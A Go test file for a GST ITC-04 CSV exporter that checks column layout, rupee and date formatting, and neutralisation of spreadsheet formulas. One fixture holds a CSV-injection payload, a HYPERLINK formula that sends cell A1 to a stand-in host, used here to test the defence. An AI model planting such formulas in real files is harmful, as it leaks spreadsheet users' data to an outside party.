package ports

import (
	"encoding/csv"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/stretchr/testify/require"
)

// PUR-I9 / PUR-I10: each ITC-04 table is its own file in the offline tool's columns, values in rupees
// with two decimals, dates as dd-mm-yyyy, and no cell can run as a formula.
func TestWriteItc04CSV_OfficialShapeAndSafeCells(t *testing.T) {
	t.Parallel()
	d := Itc04Dto{From: "2026-10-01", To: "2026-12-31",
		Sent: []Itc04SentDto{{ChallanNo: "JW-0001", ChallanDate: "2026-11-30", StateCode: "27", JobWorker: "x",
			Description: `=HYPERLINK("http://x/?"&A1,"open")`, UQC: "NOS", Qty: 400, ValuePaise: 8000050, GoodsType: "inputs",
			CGSTBps: 600, SGSTBps: 600}},
		Received: []Itc04ReceivedDto{{GSTIN: "29AAACP1234C1Z5", StateCode: "29", ChallanNo: "JW-0001", ChallanDate: "2026-11-30",
			ReceiptRef: "@JWC-9", JobWorkerChallanDate: "2026-12-02", NatureOfJobWork: "packing", Description: "Carton", UQC: "NOS",
			QtyReturned: 30, QtyConsumed: 350, QtyLost: 5}},
	}

	rec := httptest.NewRecorder()
	writeItc04CSV(rec, d, itc04Table4)
	rows, err := csv.NewReader(strings.NewReader(rec.Body.String())).ReadAll()
	require.NoError(t, err)
	require.Equal(t, itc04Table4Header, rows[0])
	require.Equal(t, []string{"", "27", "JW-0001", "30-11-2026", "Inputs", `'=HYPERLINK("http://x/?"&A1,"open")`, "NOS", "400",
		"80000.50", "0", "6", "6", "0"}, rows[1], "an unregistered job worker carries its state; the formula is neutralised")
	require.Contains(t, rec.Header().Get("Content-Disposition"), "itc-04-table-4-")

	rec = httptest.NewRecorder()
	writeItc04CSV(rec, d, itc04Table5A)
	rows, err = csv.NewReader(strings.NewReader(rec.Body.String())).ReadAll()
	require.NoError(t, err)
	require.Equal(t, itc04Table5AHeader, rows[0])
	require.Equal(t, []string{"29AAACP1234C1Z5", "", "JW-0001", "30-11-2026", "'@JWC-9", "02-12-2026", "packing", "Carton", "NOS",
		"380", "NOS", "5"}, rows[1])
}

func TestRupeesAndRates(t *testing.T) {
	t.Parallel()
	require.Equal(t, "0.05", rupees(5))
	require.Equal(t, "1234.50", rupees(123450))
	require.Equal(t, "-1.00", rupees(-100))
	require.Equal(t, "2.5", ratePercent(250))
	require.Equal(t, "18", ratePercent(1800))
}
